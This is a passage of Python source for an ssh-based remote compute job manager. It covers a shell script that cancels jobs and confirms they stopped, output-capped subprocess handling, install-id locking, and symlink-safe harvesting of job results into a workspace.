#:     that exit code to `rc`, and the job would seem to have ended by itself.
#:     After that its number is free for others and `pid` is dropped; while it
#:     lives it is in one of the groups that are `known` by then.
#:   * The wrapper dies of the first signal, and nothing else on record leads to a
#:     process with a session of its own. So `send` notes the job's groups in
#:     `cancel` before it signals them: another stop or a refresh may come at any
#:     moment, and this stop may be cut short. It only adds to the note, because
#:     two stops may be at work. In the end `left` replaces the note by what is
#:     still there, so that a number is not asked about once its group has gone.
#:   * A full disk must not prevent the stop, nor cost the note of an earlier one.
#:     So a note is replaced only by one that has been written. bash 3.2, which
#:     macOS has, puts what `echo` could not write into its next output instead, so
#:     a subshell does the writing. A redirection that fails on a special builtin,
#:     `:` for instance, ends dash. And zsh with `noclobber` appends to no file that
#:     is not there, so `touch` makes it first.
#:   * On another machine than the job's, nothing is confirmed, and the note that a stop
#:     has left there has to stay as it is.
_SSH_STOP = r"""
left() {
  [ -f "$own/cancel" ] || return 1
  (echo "groups $boot $1") 2>/dev/null >| "$own/cancel.tmp" &&
    mv -f "$own/cancel.tmp" "$own/cancel" 2>/dev/null
  return 0
}
over() {
  rc=$(code)
  case "$rc" in
    [0-9]|[0-9][0-9]|[0-9][0-9][0-9]) left; how="ended $rc" ;;
    *) if elsewhere; then how="elsewhere $where"
       elif left || [ -s "$own/stopped" ]; then how=stopped; fi ;;
  esac
  echo "$tag $how"
  exit 0
}
look || look || over
look TERM || look TERM || over
pid=
for _ in 1 2 3 4 5 6 7 8 9 10; do look || look || over; sleep 1; done
for _ in 1 2 3; do look KILL || look KILL || over; sleep 1; done
look || look || over
left "$there,$hidden"
[ "$there" = - ] || echo "process group survived SIGKILL: ${there#-,}" >&2
[ "$hidden" = - ] || echo "this host does not show whose process group" \
  "${hidden#-,} is; it has a number of the job, so it was not signalled" >&2
exit 1
"""


def _ssh_job_dir(job_id: str) -> str:
    """Where a job works on its host. No release has ever used another place."""
    return f"~/.openai4s-jobs/{job_id}"


def _ssh_own_dir(workdir: str) -> str:
    """Where the host keeps what it has to know about a job that works in ``workdir``."""
    jobs, _, job_id = workdir.rpartition("/")
    return f"{jobs}/.state/{job_id}"


def _ssh_boot(name: str) -> str:
    """Set ``name`` to what a machine has only until it is started again.

    Containers on one machine have the same boot id, but each has a list of processes of
    its own. An account that may start no more processes can get the first and not the
    second. That would look like another start of the machine, after which none of the
    job's numbers is the job's any more. So half of it is nothing: then nobody knows.
    """
    return (
        f"{name}=$({{ cat /proc/sys/kernel/random/boot_id && "
        "{ readlink /proc/self/ns/pid; :; } || sysctl -n kern.bootsessionuuid; } "
        "2>/dev/null | tr -cd '0-9A-Za-z-'); "
        f"[ ! -L /proc/self/ns/pid ] || case ${name} in *pid*) ;; *) {name}= ;; esac; "
    )


def _ssh_job_vars(pgid: str, pid: str, workdir: str) -> str:
    """What the record has of a job, for the scripts above."""
    return (
        '[ -z "${ZSH_VERSION:-}" ] || emulate -R zsh; '
        "unset IFS GREP_OPTIONS; set +e +f +u; "
        f"pgid={shlex.quote(str(pgid or ''))}; pid={shlex.quote(str(pid or ''))}; "
        f"dir={workdir}; own={_ssh_own_dir(workdir)}; {_ssh_boot('boot')}"
        f"mark={_SSH_WRAPPER_MARK}; tag={_SSH_CANCEL_TAG};"
    )


def _ssh_cancel_script(pgid: str, pid: str, workdir: str) -> str:
    """Stop every process of the job, then confirm that none is left.

    Exit 0 is that confirmation, and it rests on the host's own process list.
    Each of these has reported success over a job that was still running:

      * signalling only the wrapper's pid, which reaches none of the processes
        that hold the allocation;
      * taking ``$!`` for the process group. In a non-interactive login shell it
        is not, and the group that was signalled often did not exist. ``pgid``
        is the group the host itself read back at submit;
      * never escalating to SIGKILL;
      * not looking again afterwards;
      * looking for that one group. ``timeout_seconds`` puts the command under
        timeout(1), which leads a process group of its own, and a command can
        do as much by itself.

    So the job is worked out from the whole list: the recorded group and the
    session of the same number, every descendant of the wrapper, and all the
    groups these are in. That also finds a job an earlier release submitted.
    macOS lists no sessions, so once the wrapper is gone there, the deadline's
    group is known only because ``pgid`` names it. A process that left its
    parent, its group and its session, as a daemon does, is not found. Nor is
    one that another service runs for the job, such as a container.

    Numbers are used again, and the record may be days old. So once the wrapper
    is gone, Linux is asked about the processes whose group or session has one of
    them. A process that works or writes in the job's directory, or has the name
    of that in its environment, vouches for the others. If none does, they are
    somebody else's and are left alone, and so are they if one that has the number
    as its own is plainly not the job's. If one of them cannot be read, or is not
    shown at all, nobody can tell. It gets no signal, and the stop is not
    confirmed, unless the job has left an exit code. macOS does not tell at all.
    There, a number counts if no process has it as its pid, unless the wrapper of
    another job or what descends from it is in that group. That of the deadline
    counts also if a ``timeout`` without a parent has it. A process that has the
    number of another group of the job, which an earlier stop has noted, is not
    signalled there either, and the stop is not confirmed. 0 is "my own group" and
    1 is init's, so neither ever counts. On macOS another job can still be stopped
    in the place of this one, because nothing says whose it is: if 1.0.4 or earlier
    has started it and its wrapper has the number of this one's by now, or if its
    wrapper was killed on its own and the rest has a number of this job.

    Exit 0 says nothing about who ended the job: one that had finished an hour
    earlier was reported as cancelled, with its results still on the host. The
    script therefore prints what it found as well:

      * ``ended <code>``: the job left an exit code of its own, before the
        stop or during it. One killed by the signal leaves none, because the
        shell that writes ``rc`` is signalled too;
      * ``stopped``: it left none, and this stop or an earlier one had
        signalled it (``cancel`` is that note). The note is looked for once the
        job is seen to be gone, never before: a stop running beside this one
        leaves its note first and signals second;
      * ``vanished``: it left none, and no stop had;
      * ``removed``: the same, and its directory was not there either;
      * ``elsewhere <name>``: it left none, nothing of it was found, and it was started
        on another machine: one that has neither this one's name nor its boot id. This
        confirms nothing.

    ``stopped`` is also the answer for a job without a number, on record or on the
    host, and for one that an earlier stop has kept from starting. It has not run, and
    from now on it cannot.
    """
    first = f"{_ssh_job_vars(pgid, pid, workdir)} how=vanished\n"
    if pgid or pid:
        first += '[ -d "$dir" ] || how=removed\n'
    else:
        first += _SSH_LATE
    return f"{first}{_SSH_LOOK}{_SSH_STOP}"


class _BoundedSink:
    """Read everything a stream produces; keep at most ``cap`` bytes of it.

    Draining and *retaining* are two different requirements, and conflating
    them is the whole bug this exists for. The pipe has to be drained or the
    remote blocks on write and the command never finishes; nothing says the
    bytes have to be kept. So the excess is read and dropped, and how much was
    dropped is remembered — a truncation nobody mentions reads as "that was all
    the output there was".

    ``keep="head"`` for stdout, which is parsed and whose answer arrives first;
    ``keep="tail"`` for stderr, whose last words are the ones that explain a
    failure.
    """

    def __init__(self, cap: int, *, keep: str) -> None:
        self._cap = max(0, int(cap))
        self._keep = keep
        self._buf = bytearray()
        self._dropped = 0
        self._lock = threading.Lock()

    def feed(self, chunk: bytes) -> None:
        with self._lock:
            if self._keep == "head":
                room = max(0, self._cap - len(self._buf))
                if room:
                    self._buf.extend(chunk[:room])
                self._dropped += len(chunk) - min(room, len(chunk))
            else:
                self._buf.extend(chunk)
                excess = len(self._buf) - self._cap
                if excess > 0:
                    del self._buf[:excess]
                    self._dropped += excess

    @property
    def truncated(self) -> bool:
        with self._lock:
            return self._dropped > 0

    def value(self, *, annotate: bool = False) -> bytes:
        """The retained bytes. ``annotate`` states the elision in-band.

        Only ever set for stderr: stdout is compared and parsed, so a note
        appended to it would turn a `RUNNING` probe answer into something no
        branch matches.
        """
        with self._lock:
            body = bytes(self._buf)
            dropped = self._dropped
        if not (annotate and dropped):
            return body
        return f"...({dropped} earlier stderr bytes discarded)\n".encode() + body


def _drain(stream: Any, *sinks: Any) -> None:
    try:
        if stream is not None:
            # `read` would wait until there are as many bytes as it may return.
            read = stream.read1 if hasattr(stream, "read1") else stream.read
            for chunk in iter(lambda: read(65536), b""):
                for sink in sinks:
                    sink.feed(chunk)
    except Exception:  # noqa: BLE001 - draining is best-effort
        pass


class _HeldInput:
    """The input of a command, held back until the command has printed ``after``.

    Input that is sent at once can arrive although the way back is gone, and then
    nobody knows whether the command got it. Of this one it is known.
    """

    def __init__(self, after: bytes | None) -> None:
        self._after = after
        self._tail = b""
        self._over = False
        self._turn = threading.Condition()
        #: Whether the command may have it.
        self.sent = after is None

    def feed(self, chunk: bytes) -> None:
        """Hear a piece of what the command prints."""
        if self._after is None or self.sent:
            return
        heard = self._tail + chunk
        if self._after in heard:
            with self._turn:
                self.sent = not self._over
                self._turn.notify_all()
        self._tail = heard[-len(self._after) :]

    def give_up(self) -> None:
        """The command has ended, or says no more. What it has not got by now it never
        gets."""
        with self._turn:
            self._over = True
            self._turn.notify_all()

    def wait(self) -> bool:
        """Whether to send it, as soon as that is known."""
        with self._turn:
            self._turn.wait_for(lambda: self.sent or self._over)
            return self.sent


class CappedTimeout(subprocess.TimeoutExpired):
    """A ``TimeoutExpired`` that says whether the command may have got its input."""

    input_sent = True


class CappedProcess(subprocess.CompletedProcess):
    """A ``CompletedProcess`` that says whether its output was cut short, and whether
    the command may have got its input."""

    def __init__(
        self,
        args: Any,
        returncode: int,
        stdout: bytes,
        stderr: bytes,
        *,
        stdout_truncated: bool = False,
        stderr_truncated: bool = False,
        input_sent: bool = True,
    ) -> None:
        super().__init__(args, returncode, stdout, stderr)
        self.stdout_truncated = stdout_truncated
        self.stderr_truncated = stderr_truncated
        self.input_sent = input_sent


def _run_capped(
    argv: list[str],
    *,
    timeout: float,
    input: bytes | None = None,
    input_after: bytes | None = None,
    stdout_cap: int | None = None,
    stderr_cap: int | None = None,
) -> CappedProcess:
    """``subprocess.run(capture_output=True)`` with the memory actually bounded.

    Every command this module runs against an ssh alias talks to a machine we
    do not control, and `capture_output=True` accumulates whatever that machine
    says in the daemon's heap until the timeout expires. A forced command or a
    chatty login profile — deliberate or merely misconfigured — therefore has a
    window measured in minutes to write as fast as the link allows, and the
    per-command timeout is the only thing bounding it. `ssh()` even truncates
    its result to 64 KiB *after* the fact, which bounds what the caller sees and
    not what the daemon allocated.

    The contract is deliberately `subprocess.run`'s: the same
    ``TimeoutExpired``/``OSError`` come out, so every existing handler still
    applies, and callers read ``.returncode``/``.stdout``/``.stderr`` unchanged.
    What differs is that the pipes are drained by their own threads into
    :class:`_BoundedSink`, so a stalled read cannot deadlock the other stream
    and the retained bytes have a ceiling.

    Over-cap output is dropped, not fatal: the process is left to finish
    normally, because killing it would turn "the remote was noisy" into a
    corrupted protocol answer. The kill is reserved for the deadline.

    With ``input_after``, the command gets ``input`` only once it has printed that.
    ``input_sent``, on the result and on the timeout, says whether it came to that.

    The ceilings are read here rather than bound as default argument values, so
    the module constants stay a knob at runtime instead of being frozen into
    this signature at import.
    """
    stdout_cap = _REMOTE_STDOUT_CAP if stdout_cap is None else stdout_cap
    stderr_cap = _STDERR_TAIL_BYTES if stderr_cap is None else stderr_cap
    popen_kwargs: dict[str, Any] = {
        "stdout": subprocess.PIPE,
        "stderr": subprocess.PIPE,
    }
    if input is not None:
        popen_kwargs["stdin"] = subprocess.PIPE
    proc = subprocess.Popen(argv, **popen_kwargs)

    out = _BoundedSink(stdout_cap, keep="head")
    err = _BoundedSink(stderr_cap, keep="tail")
    held = _HeldInput(input_after)

    def _read_stdout() -> None:
        _drain(proc.stdout, out, held)
        held.give_up()

    workers = [
        threading.Thread(target=_read_stdout, daemon=True),
        threading.Thread(target=_drain, args=(proc.stderr, err), daemon=True),
    ]

    def _feed_stdin() -> None:
        # Its own thread: a script larger than the pipe buffer would otherwise
        # block here while the child is blocked writing output nobody is
        # reading yet.
        try:
            if held.wait() and proc.stdin is not None:
                proc.stdin.write(input or b"")
        except Exception:  # noqa: BLE001 - a closed stdin is the child's answer
            pass
        finally:
            try:
                if proc.stdin is not None:
                    proc.stdin.close()
            except Exception:  # noqa: BLE001
                pass

    if input is not None:
        workers.append(threading.Thread(target=_feed_stdin, daemon=True))
    for worker in workers:
        worker.start()

    timed_out = {"v": False}

    def _watchdog() -> None:
        timed_out["v"] = True
        try:
            proc.kill()
        except Exception:  # noqa: BLE001
            pass

    watchdog = threading.Timer(timeout, _watchdog)
    watchdog.start()
    try:
        returncode = proc.wait()
    finally:
        watchdog.cancel()
        # One budget across all the drainers, not five seconds each.
        #
        # Normally they are already finished: the process exited, so its pipes
        # are at EOF. They are not when a *grandchild* inherited them and
        # outlived the kill — `sh -c "sleep 30"` on a shell that forks rather
        # than execs is exactly that — and then each drainer blocks until the
        # grandchild exits. Per-thread joins turned a 0.5s deadline into a 10s
        # return; a shared budget bounds the overshoot to `_DRAIN_JOIN_S`
        # whatever is holding the far end. Nothing is lost by not waiting: the
        # sinks are read under their own lock, and the threads are daemons.
        deadline = time.monotonic() + _DRAIN_JOIN_S
        for worker in workers:
            worker.join(timeout=max(0.0, deadline - time.monotonic()))
        held.give_up()
    if timed_out["v"]:
        late = CappedTimeout(
            argv, timeout, output=out.value(), stderr=err.value(annotate=True)
        )
        late.input_sent = held.sent
        raise late
    return CappedProcess(
        argv,
        returncode,
        out.value(),
        err.value(annotate=True),
        stdout_truncated=out.truncated,
        stderr_truncated=err.truncated,
        input_sent=held.sent,
    )


def _now_ms() -> int:
    return int(time.time() * 1000)


#: Where the byoc owner tag lives, relative to the data dir.
_INSTALL_ID_FILE = "install-id"
_INSTALL_ID_LOCK = threading.Lock()


def _legacy_install_id_path() -> Path | None:
    """Where builds before the data-dir move kept the install id, if anywhere.

    Read only, never written: it was ``~/.openai4s/install-id`` whatever the
    data dir was, and an install that already tagged sandboxes with it has to
    keep reading as their owner after the move.
    """
    try:
        return Path.home() / ".openai4s" / _INSTALL_ID_FILE
    except RuntimeError:  # no resolvable home directory
        return None


def _read_install_id(path: Path | None) -> str | None:
    """The id stored at ``path``, or None when there is none worth using.

    An empty or undecodable file counts as absent. The old resolver used an
    empty file's ``""`` as the owner tag, and a non-UTF-8 one raised out of
    the constructor.
    """
    if path is None:
        return None
    try:
        value = path.read_text("utf-8").strip()
    except (FileNotFoundError, ValueError):
        return None
    return value or None


@contextmanager
def _install_id_lock(path: Path) -> Iterator[None]:
    """Serialize publishers across sessions and processes.

    Keep the lock file in place: unlinking it would let a new caller lock a
    different inode while an existing waiter still holds the old one. Closing
    the descriptor releases the OS lock, including when a process exits.
    """
    with _INSTALL_ID_LOCK:
        fd = os.open(path, os.O_CREAT | os.O_RDWR, 0o600)
        try:
            if sys.platform == "win32":
                import msvcrt

                msvcrt.locking(fd, msvcrt.LK_LOCK, 1)
            else:
                import fcntl

                fcntl.flock(fd, fcntl.LOCK_EX)
            yield
        finally:
            os.close(fd)


def _publish_install_id(path: Path, install_id: str) -> str:
    """Store ``install_id`` at ``path``, unless another manager got there first.

    Returns the id this process should use. Each session builds its own
    manager, so on a fresh data dir two can resolve at once. The old resolver
    checked for the file, then wrote it. Both racers could mint, and the one
    whose write lost tagged its sandboxes with an id no later run would read
    back. Hold a lock through the re-read and atomic publication, including
    corrupt-file repair and filesystems without hard links. Otherwise those
    two replace paths can overwrite an id another manager has already used.

    Never raises. An id that cannot be persisted still serves this run, as
    before.
    """
    try:
        path.parent.mkdir(mode=0o700, parents=True, exist_ok=True)
        with _install_id_lock(path.parent / ".install-id.lock"):
            winner = _read_install_id(path)
            if winner:
                return winner
            fd, staged = tempfile.mkstemp(prefix=".install-id-", dir=path.parent)
            try:
                with os.fdopen(fd, "w", encoding="utf-8") as fh:
                    fh.write(install_id)
                try:
                    os.link(staged, path)
                    return install_id
                except FileExistsError:
                    winner = _read_install_id(path)
                    if winner:
                        return winner
                    # Present but empty or undecodable: repair under the lock.
                except OSError:
                    pass  # a filesystem without hard links
                os.replace(staged, path)
                return install_id
            finally:
                try:
                    os.unlink(staged)
                except OSError:
                    pass  # already moved into place by os.replace
    except OSError:
        return install_id


def _open_store(cfg: Any):
    """The Store this manager records jobs in.

    Resolved from cfg rather than injected because the dispatcher builds the
    manager lazily from cfg alone. Returns None rather than raising: a manager
    that cannot reach the database degrades to in-memory bookkeeping, which is
    the old behaviour — worse, but better than refusing to run a job at all.
    """
    try:
        from openai4s.store import get_store

        return get_store(cfg.db_path)
    except Exception:  # noqa: BLE001
        return None


def _discover_providers(skills_dir: Path) -> dict[str, dict]:
    """Map provider id -> {id, dir, provider_py, meta}. A provider is a
    ``remote-compute-<id>`` skill dir with a ``provider.json`` (declaring its
    ``id``) and a ``provider.py`` exporting ``PROVIDER``."""
    out: dict[str, dict] = {}
    if not skills_dir.exists():
        return out
    for child in sorted(skills_dir.iterdir()):
        if not child.is_dir() or not child.name.startswith("remote-compute-"):
            continue
        # ssh is a built-in family (no confined helper), not a byoc provider.
        if child.name == "remote-compute-ssh":
            continue
        pj = child / "provider.json"
        pp = child / "provider.py"
        if not (pj.exists() and pp.exists()):
            continue
        try:
            meta = json.loads(pj.read_text("utf-8"))
        except (OSError, ValueError):
            continue
        pid = meta.get("id")
        if not pid:
            continue
        out[str(pid)] = {
            "id": str(pid),
            "dir": child,
            "provider_py": str(pp),
            "meta": meta,
        }
    return out


def _rmtree_at(parent_fd: int, name: str) -> None:
    """Recursively remove ``name`` under ``parent_fd`` using only ``*at``
    syscalls.

    ``shutil.rmtree`` takes a pathname and re-resolves it, so a cell that swaps
    the ``hpc`` parent for a symlink between the ``O_NOFOLLOW`` open of the root
    and the removal could redirect it outside the workspace. Anchoring every
    step to a directory fd removes that pathname re-resolution entirely.
    """
    try:
        st = os.lstat(name, dir_fd=parent_fd)
    except FileNotFoundError:
        return
    if stat.S_ISDIR(st.st_mode):
        fd = os.open(
            name, os.O_RDONLY | os.O_DIRECTORY | os.O_NOFOLLOW, dir_fd=parent_fd
        )
        try:
            for entry in os.listdir(fd):
                _rmtree_at(fd, entry)
        finally:
            os.close(fd)
        os.rmdir(name, dir_fd=parent_fd)
    else:
        # A symlink or plain file: unlink the entry itself, never its target.
        os.unlink(name, dir_fd=parent_fd)


def _copytree_at(src: Path, parent_fd: int, name: str) -> None:
    """Copy ``src`` into a fresh directory ``name`` created under ``parent_fd``.

    The destination side uses ``*at`` syscalls so a swapped parent pathname
    cannot redirect the write outside the opened root (the cross-device fallback
    from :meth:`_publish_harvest`). Symlinks in ``src`` are skipped: the staging
    tree is host-built from the verified manifest, so a link has no place in a
    harvested result, and following one could leave the workspace.
    """
    os.mkdir(name, 0o700, dir_fd=parent_fd)
    fd = os.open(name, os.O_RDONLY | os.O_DIRECTORY | os.O_NOFOLLOW, dir_fd=parent_fd)
    try:
        for entry in sorted(os.scandir(src), key=lambda e: e.name):
            if entry.is_symlink():
                continue
            if entry.is_dir(follow_symlinks=False):
                _copytree_at(Path(entry.path), fd, entry.name)
            elif entry.is_file(follow_symlinks=False):
                dst_fd = os.open(
                    entry.name,
                    os.O_WRONLY | os.O_CREAT | os.O_EXCL | os.O_NOFOLLOW,
                    0o600,
                    dir_fd=fd,
                )
                with open(entry.path, "rb") as source, os.fdopen(dst_fd, "wb") as dest:
                    shutil.copyfileobj(source, dest)
    finally:
        os.close(fd)


class ComputeManager:
    """One per session/kernel. Owns provider discovery and durable job
    bookkeeping. Thread-safe for the handful of ops the dispatcher drives.

    There is no background poller: ``result()`` is what probes the remote and
    harvests. A job nobody polls is never harvested, which is why the SDK
    tells the agent to call ``.result()`` again rather than to wait. The one
    exception is a stop that finds its job already over: it harvests too.
    """

    # The cancel script waits out a 10s SIGTERM grace period plus a second
    # after SIGKILL, so the ssh call needs headroom over that or the client
    # gives up before the remote has finished confirming.
    _CANCEL_TIMEOUT_S = 45

    # Hard host-side ceiling on one helper op. The helper's own poll budget
    # bounds its .phase loop, not a wedged provider SDK socket.
    _HELPER_TIMEOUT_S = 300.0

    def __init__(
        self,
        cfg: Any,
        store: Any = None,
        workspace: Any = None,
        resource_admission: Any = None,
        turn_stopped: Callable[[], bool] | None = None,
        delegated: Callable[[], bool] | None = None,
    ):
        self.cfg = cfg
        # Whether somebody has stopped the turn, or the background Cell, that a
        # submit comes from. A job that is on no record yet is then given up.
        self._turn_stopped = turn_stopped or (lambda: False)
        # Whether this manager serves a sub-agent. It works in its parent's
        # workspace, so the jobs on record there are not all its own.
        self._delegated = delegated or (lambda: False)
        # The containment base for the direct scp surface. None falls back to
        # the process cwd, which is right for the CLI and wrong for nothing —
        # the Web path supplies the session workspace explicitly.
        self._workspace = workspace
        # Which session owns the jobs this manager creates. The workspace path is
        # a stable per-session identity (it survives a restart), so a recovered
        # job — and the destination its harvest is published to — is filtered to
        # the session that submitted it. None is the CLI / global context.
        self._owner_key = str(workspace) if workspace else None
        self._providers = _discover_providers(Path(cfg.skills_dir))
        self._install_id = self._resolve_install_id(cfg.data_dir)
        self._store = store if store is not None else _open_store(cfg)
        # Optional RL resource boundary.  The ordinary compute surface stays
        # compatible when no controller is supplied; callers that own a
        # durable admission controller bind it to the same job ids used by the
        # compute ledger so recovery can continue through the same lifecycle.
        self._resource_admission = resource_admission
        # In-memory view of the durable records. The database is the source of
        # truth; this is a cache so the hot path does not re-read on every poll.
        self._jobs: dict[str, dict] = {}
        # byoc sandbox reuse: provider-id -> sandbox_id (warm container).
        self._sandboxes: dict[str, str] = {}
        # When each warm sandbox expires, as an absolute epoch. Kept beside
        # `_sandboxes` rather than derived per submit because a *reused*
        # container has already spent part of its life: the second job into a
        # one-hour sandbox created forty minutes ago has ten minutes, not another
        # hour (HARVEST_MARGIN_S). Only an absolute deadline can express that.
        self._sandbox_deadlines: dict[str, float] = {}
        # What became of the last sandbox of a provider, if that is gone though nobody
        # here asked for it. The next job that gets a new one says so. With its id, if
        # a submit destroyed it to make room: the others wait for the new one by that.
        self._lost_sandbox: dict[str, tuple[str, str]] = {}
        # Jobs whose directory was cleared out of the sandbox they had run in.
        self._cleared: set[str] = set()
        self._lock = threading.RLock()
        self._limit: int | None = None
        # What a cancel or a close collected, until the caller that registers
        # files as Artifacts takes it. Per thread, because one manager serves the
        # agent and its background Cells, and each registers its own.
        self._stopped = threading.local()
        # Whether this manager ever began to put a job's files into the workspace.
        self.has_published = False
        # Harvest into the *session workspace*, which is what both the docs
        # ("harvests out.tar.gz back into the workspace under hpc/<job_id>/")
        # and the bundled skills describe. It used to land under the global
        # data dir, so every documented success path — harvest, then
        # `host.save_artifact(path)` on a featured file — hit "path escapes the
        # workspace" from the Host file service, which only resolves inside the
        # session root. A job could not publish its own outputs.
        #
        # Without a workspace (the CLI) the data dir is still the right home.
        self._hpc_root = Path(workspace or cfg.data_dir) / "hpc"
        self._hpc_root.mkdir(parents=True, exist_ok=True)
        # Resolved once, at construction, before any cell has run: the value a
        # later harvest must still be contained by. `_hpc_root` lives inside the
        # kernel-writable workspace, so a cell can replace it — or pre-create a
        # per-job dir — with a symlink and redirect the harvest anywhere the
        # daemon can write. `_safe_harvest_dest` checks against this.
        self._hpc_root_real = os.path.realpath(self._hpc_root)
        # Remote outputs are *extracted and hashed* here, always under the data
        # dir and never in the kernel-writable workspace. The workspace copy
        # under `_hpc_root` exists only so `host.save_artifact` (which requires a
        # path inside the session root) can reach the files — but building the
        # manifest there let a cell plant `hpc/<job_id>/<declared-output>` before
        # polling, so an exit-0 job was marked succeeded with locally forged
        # bytes. The trusted manifest is built from this host-owned staging, and
        # only then is the verified tree published into the workspace.
        self._hpc_stage_root = Path(cfg.data_dir) / "hpc-stage"
        self._hpc_stage_root.mkdir(parents=True, exist_ok=True)
        if self._delegated():
            with _SUB_AGENTS_LOCK:
                _SUB_AGENTS.add(self)
        self._rehydrate()
        self._reconcile_resource_admission()
        self._confinement_mode = _confinement_mode()
        # The default for the *unconfined* helper form only. `_run_helper`
        # passes `expect_confined=1` whenever it actually wraps, so the boundary
        # and the check that verifies it always travel together; this default is
        # what the degraded `auto` fallback uses, where asking for the check
        # would only make the helper exit 71 while proving nothing.
        self._require_confinement = False

    def _reconcile_resource_admission(self) -> None:
        """Repair admission transitions that were interrupted after compute."""
        if self._resource_admission is None or self._store is None:
            return
        try:
            records = self._resource_admission.state()
        except Exception:
            return
        for record in records:
            if record.state not in {"running", "reserved", "unknown"}:
                continue
            try:
                row = self._store.get_compute_job(record.allocation_id)
                if row is None or not states.is_terminal(row.get("status")):
                    continue
                if (
                    record.state in {"running", "unknown"}
                    or record.provider_receipt is not None
                ):
                    terminal_at = row.get("terminal_at")
                    if isinstance(terminal_at, int) and not isinstance(
                        terminal_at, bool
                    ):
                        self._resource_admission.finish(
                            record.allocation_id, terminal_at=terminal_at
                        )
                    else:
                        self._resource_admission.finish(record.allocation_id)
                elif record.provider_receipt is None:
                    self._resource_admission.release(record.allocation_id)
            except Exception as exc:  # noqa: BLE001 - retain conservatively
                self._event(
                    record.allocation_id,
                    "resource_admission_unknown",
                    {"reason": f"restart reconciliation failed: {exc}"},
                )

    def _resource_request(self, kw: dict) -> Any | None:
        """Decode an optional provider-neutral resource request."""
        raw = kw.get("resource_request")
        if raw is None:
            return None
        if self._resource_admission is None:
            raise ComputeError(
                "resource_request was supplied but resource admission is not configured",
                "resource_admission_unavailable",
                indeterminate=False,
            )
        from openai4s.rl import ResourceRequest

        if isinstance(raw, ResourceRequest):
            return raw
        if not isinstance(raw, dict):
            raise ComputeError(
                "resource_request must be an object",
                "invalid_request",
                indeterminate=False,
            )
        try:
            return ResourceRequest(**raw)
        except (TypeError, ValueError) as exc:
            raise ComputeError(
                f"invalid resource_request: {exc}",
                "invalid_request",
                indeterminate=False,
            ) from exc

    def _resource_enabled(self, kw: dict) -> bool:
        return (
            self._resource_admission is not None
            and kw.get("resource_request") is not None
        )

    def _admit_resource(self, job_id: str, kw: dict) -> bool:
        """Reserve resources after the durable compute claim.

        Admission runs before any provider contact, so a request that waits
        for capacity, or an admission that fails (a lost revision CAS on a
        shared ledger), is definitive: nothing was reserved or submitted. The
        staging claim is dropped rather than closed, so a retry with the same
        idempotency key is not refused as a duplicate.
        """
        request = self._resource_request(kw)
        if request is None:
            return False
        try:
            result = self._resource_admission.admit(job_id, request)
        except Exception as exc:  # noqa: BLE001 - admission is fail-closed
            self._discard_claim(
                job_id, f"resource admission failed: {exc}", "resource_admission_error"
            )
            raise ComputeError(
                f"resource admission failed: {exc}",
                "resource_admission_error",
                indeterminate=False,
            ) from exc
        if result.status == "waiting":
            self._discard_claim(
                job_id,
                "resource admission waiting for capacity",
                "resource_admission_waiting",
            )
            raise ComputeError(
                "requested resources are currently unavailable",
                "resource_admission_waiting",
                indeterminate=False,
            )
        return True

    def _discard_claim(self, job_id: str, reason: str, termination: str) -> None:
        """Drop a staging claim for which no provider was ever contacted."""
        if self._store is None:
            return
        try:
            self._store.delete_compute_job(job_id)
        except Exception:  # noqa: BLE001 - close the claim definitively instead
            self._persist_terminal(
                job_id,
                status=states.FAILED,
                reason=reason,
                termination_reason=termination,
                terminal_at=_now_ms(),
            )

    def _bind_and_start_resource(self, job_id: str, receipt: str) -> bool:
        """Bind a provider receipt and start accounting before reporting running."""
        if self._resource_admission is None:
            return True
        try:
            if self._resource_admission.get(job_id) is None:
                return True
            self._resource_admission.bind_receipt(job_id, receipt)
            self._resource_admission.start(job_id)
            return True
        except Exception as exc:  # noqa: BLE001 - retain a conservative lease
            reason = f"resource admission receipt binding failed: {exc}"
            self._persist(
                job_id,
                status=states.UNKNOWN,
                reason=reason,
                termination_reason=states.REASON_SUBMIT_INDETERMINATE,
            )
            self._event(job_id, "resource_admission_unknown", {"reason": reason})
            return False

    def _release_resource(self, job_id: str) -> None:
        if self._resource_admission is None:
            return
        try:
            record = self._resource_admission.get(job_id)
            if record is not None and record.state == "reserved":
                self._resource_admission.release(job_id)
        except Exception as exc:  # noqa: BLE001 - preserve conservative usage
            self._event(
                job_id,
                "resource_admission_unknown",
                {"reason": f"resource release failed: {exc}"},
            )

    def _finish_resource(
        self,
        job_id: str,
        *,
        state: str = "completed",
        terminal_at: int | None = None,
    ) -> None:
        if self._resource_admission is None:
            return
        try:
            record = self._resource_admission.get(job_id)
            if record is not None and (
                record.state in {"running", "unknown"}
                or (record.state == "reserved" and record.provider_receipt is not None)
            ):
                if terminal_at is None and self._store is not None:
                    row = self._store.get_compute_job(job_id)
                    candidate = row.get("terminal_at") if row else None
                    if isinstance(candidate, int) and not isinstance(candidate, bool):
                        terminal_at = candidate
                kwargs: dict[str, Any] = {"state": state}
                if terminal_at is not None:
                    kwargs["terminal_at"] = terminal_at
                self._resource_admission.finish(job_id, **kwargs)
            elif record is not None and record.state == "reserved":
                # An indeterminate submit never bound a receipt; release it now
                # as restart reconciliation would, instead of holding it until
                # the next restart.
                self._resource_admission.release(job_id)
        except Exception as exc:  # noqa: BLE001 - terminal compute state remains
            self._event(
                job_id,
                "resource_admission_unknown",
                {"reason": f"resource finish failed: {exc}"},
            )

    def _safe_harvest_dest(self, job_id: str) -> Path:
        """The per-job harvest directory, proven to be under the hpc root.

        The hpc root sits inside the kernel-writable workspace, so a cell can
        turn ``hpc``, ``hpc/<job_id>``, or a child into a symlink before a
        harvest runs — and the subsequent ``mkdir``, ``safe_extract_tar`` and
        ``shutil.copy2`` would follow it, writing remote bytes anywhere the
        daemon can. ``safe_extract_tar`` guards the archive's *contents*; this
        guards the destination the contents land in.

        A symlink anywhere on the path is refused, and the resolved directory
        is re-checked for containment against the root resolved at construction
        — before any cell had run.

        It is called what the workspace calls it, since the files are registered
        by that name.
        """
        name = harvest_dir_name(job_id)
        if os.path.islink(self._hpc_root):
            raise ComputeError(
                "the harvest root is a symlink; refusing to write through it",
                "unsafe_archive",
            )
        self._hpc_root.mkdir(parents=True, exist_ok=True)
        dest = self._hpc_root / name
        if dest.is_symlink():
            raise ComputeError(
                f"the harvest directory for {name!r} is a symlink; refusing",
                "unsafe_archive",
            )
        dest.mkdir(parents=True, exist_ok=True)
        real_dest = os.path.realpath(dest)
        if os.path.commonpath((self._hpc_root_real, real_dest)) != self._hpc_root_real:
            raise ComputeError(
                f"the harvest directory for {name!r} escapes the hpc root",
                "unsafe_archive",
            )
        workspace = self._hpc_root.parent
        return workspace / harvest_folder(workspace, job_id)

